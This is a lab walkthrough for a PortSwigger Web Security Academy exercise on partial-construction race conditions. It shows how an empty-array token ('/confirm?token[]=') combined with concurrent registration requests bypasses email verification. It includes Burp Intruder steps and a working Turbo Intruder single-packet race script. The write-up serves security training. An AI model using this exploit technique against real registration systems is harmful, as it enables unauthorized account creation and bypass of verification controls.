---
title: "Partial Construction Race Condition | PortSwigger"
description: >-
  Partial Construction Race Condition notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: stopwatch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Partial Construction Race Condition

### Partial Construction Race Conditions

{% embed URL="https://portswigger.net/web-security/race-conditions/lab-race-conditions-partial-construction" %}

#### Objective of the Lab

* The site offers a registration mechanism with **mail verification**.
* A **race condition** allows you to **bypass the check** and register with an arbitrary address.
* Final goal: **create an account**, log in, then **delete user `carlos`**.

#### Observed Context (registration)

* UI-side message:

<figure><img src="../../.gitbook/assets/{A18E1907-6B04-4C77-949C-F8B12AF0A421}.png" alt=""><figcaption></figcaption></figure>

Attempt to create an account with the email provided by the lab -> response:

<figure><img src="../../.gitbook/assets/{E5DDCCA7-1BEF-42AE-8C8A-8DC3AF55C4BB}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{5D9701C9-ECBC-476D-9AD8-D38EC2CA4DAF}.png" alt=""><figcaption></figcaption></figure>

Attempted with a compliant email, e.g. `jordan@ginandjuice.shop` → answer:

**“Please check your emails for your account registration link”**.

{% code overflow="wrap" %}
```bash
csrf=HggS13aIQlQSXW9Tdhh1NmOGrSYIalTN&username=wiener&email=wiener%40exploit-0ad00064047bcce1804a250e017f00f9.exploit-server.net&password=peter
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{7B94D162-1DED-46B2-B278-970DFAD645FE}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{A2F88AE9-8978-4E93-85CB-A6DF3687B997}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation Analysis (resources/users.js)

<figure><img src="../../.gitbook/assets/{61020D38-C14D-475A-9587-0A93364AA401}.png" alt=""><figcaption></figcaption></figure>

In `users.js`, we see:

* The register form sends `username`, `email`, `password`.
* The email confirmation is made via a **POST** to:
* `POST /confirm?token=...`
* Token is extracted from the URL and injected into the action of the confirmation form.

Conclusion: validation depends on an endpoint **/confirm** with a **token** transmitted in query string.

```javascript
const createRegistrationForm = () => {
    const form = document.getElementById('user-registration');

    const usernameLabel = document.createElement('label');
    usernameLabel.textContent = 'Username';
    const usernameInput = document.createElement('input');
    usernameInput.required = true;
    usernameInput.type = 'text';
    usernameInput.name = 'username';

    const emailLabel = document.createElement('label');
    emailLabel.textContent = 'Email';
    const emailInput = document.createElement('input');
    emailInput.required = true;
    emailInput.type = 'email';
    emailInput.name = 'email';

    const passwordLabel = document.createElement('label');
    passwordLabel.textContent = 'Password';
    const passwordInput = document.createElement('input');
    passwordInput.required = true;
    passwordInput.type = 'password';
    passwordInput.name = 'password';

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Register';

    form.appendChild(usernameLabel);
    form.appendChild(usernameInput);
    form.appendChild(emailLabel);
    form.appendChild(emailInput);
    form.appendChild(passwordLabel);
    form.appendChild(passwordInput);
    form.appendChild(button);
}

const confirmEmail = () => {
    const container = document.getElementsByClassName('confirmation')[0];

    const parts = window.location.href.split("?");
    const query = parts.length == 2 ? parts[1] : "";
    const action = query.includes('token') ? query : "";

    const form = document.createElement('form');
    form.method = 'POST';
    form.action = '/confirm?' + action;

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Confirm';

    form.appendChild(button);
    container.appendChild(form);
}
```

#### First Attempt and Blocking

* Attempt to force an empty confirmation:

```http
POST /confirm?token=token
```

<figure><img src="../../.gitbook/assets/{C969BCB1-E99A-4D2C-B948-62599AA6EFFB}.png" alt=""><figcaption></figcaption></figure>

* Answer: **Forbidden** → protected endpoint against empty token

<figure><img src="../../.gitbook/assets/{17D6D042-46C7-435C-9442-D9FC5D60E1ED}.png" alt=""><figcaption></figcaption></figure>

#### Bypassing Protection (alternative interpretation)

{% embed URL="https://portswigger.net/web-security/race-conditions#partial-construction-race-conditions" %}

New attempt:

```bash
/confirm?token[]=
```

* Answer: **
* Interpretation: the backend no longer blocks as Forbidden, it ** processes the value** (but indicates that it is an array).

<figure><img src="../../.gitbook/assets/{AF2023A8-A80E-46D2-A9FA-CBBFEBF17CED}.png" alt=""><figcaption></figcaption></figure>

#### Timing Observation

* The **register** request is slower:
* /~ **199 ms**

The **confirm** request is faster:

* /~ **78 ms**

<figure><img src="../../.gitbook/assets/{289847AD-FA12-4C23-A653-682E363F7785}.png" alt=""><figcaption></figcaption></figure>

Idea: **bomb** `/confirm?token[]=` during the window where the account is being created, to trigger a confirmation at the wrong time

### Exploitation

#### Method 1 — Intruder (competition)

1. Send the `POST /confirm?token[]=` request to Intruder.

<figure><img src="../../.gitbook/assets/{C4110C95-5EF1-4F6E-B08E-E6C940F4DA91}.png" alt=""><figcaption></figcaption></figure>

* Configure sending as **competitive requests** (e.g. 10).

<figure><img src="../../.gitbook/assets/{9DC02AFB-6CFC-4C98-8F2B-70938D7E15AB}.png" alt=""><figcaption></figcaption></figure>

* During this spam, from Repeater (or browser), create several accounts:
* `test1`, `test2`, `test3`,... `test7`

Check responses toIntruder:

* One of the answers ends up returning **200**

<figure><img src="../../.gitbook/assets/{6E3F2E7D-5D33-45FC-89DF-9B1CDF3BD983}.png" alt=""><figcaption></figcaption></figure>

Try to connect with test accounts:

* Observed success (e.g. `test2`).

<figure><img src="../../.gitbook/assets/{7EEA86E1-3FDD-4EFE-A8F5-7DA2B800B52A}.png" alt=""><figcaption></figcaption></figure>

#### Method 2 — Turbo Intruder (Race Single Packet Attack)

1. Select a query and send it to **Turbo Intruder**.

<figure><img src="../../.gitbook/assets/{95A1879D-38AA-4B41-B114-10CD3B29CA3F}.png" alt=""><figcaption></figcaption></figure>

* Choose the **race / single-packet** attack.

<figure><img src="../../.gitbook/assets/{54164CBD-FEB5-4DF7-A0BC-A0DC3AD2C510}.png" alt=""><figcaption></figcaption></figure>

Use this script:

Script principle (as applied here):

* File **several registrations** (`lol0..lol19` users)
* Query **many confirmations** (`/confirm?token[]=`)
* Open the gate to trigger the race condition.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )

    confirmation_email = '''POST /confirm?token[]= HTTP/2
Host: 0a0700db04dacc3080b6262500af004e.web-security-academy.net
Cookie: phpsessionid=sOwKShdkHig4oxnUpwlWZ82vFl6rwdom
Content-Length: 0

'''

    gate_name = "race1"

    for i in range(20):
        username = "lol" + str(i)
        engine.queue(target.req, [username], gate=gate_name)

    for j in range(50):
        engine.queue(confirmation_email, [], gate=gate_name)

    engine.openGate(gate_name)


def handleResponse(req, interesting):
    table.add(req)
```

<figure><img src="../../.gitbook/assets/{74D37D79-9A46-4D52-8BE7-CCBBD605E6C4}.png" alt=""><figcaption></figcaption></figure>

#### Expected Result

* At least one account is created **as if email was confirmed** (without owning the token).
* You can then connect with this account, then use the account features to reach the lab objective (deletion of `carlos`).

<figure><img src="../../.gitbook/assets/{DD4E6F03-47AB-4F9D-9D1B-18FAF8A83924}.png" alt=""><figcaption></figcaption></figure>
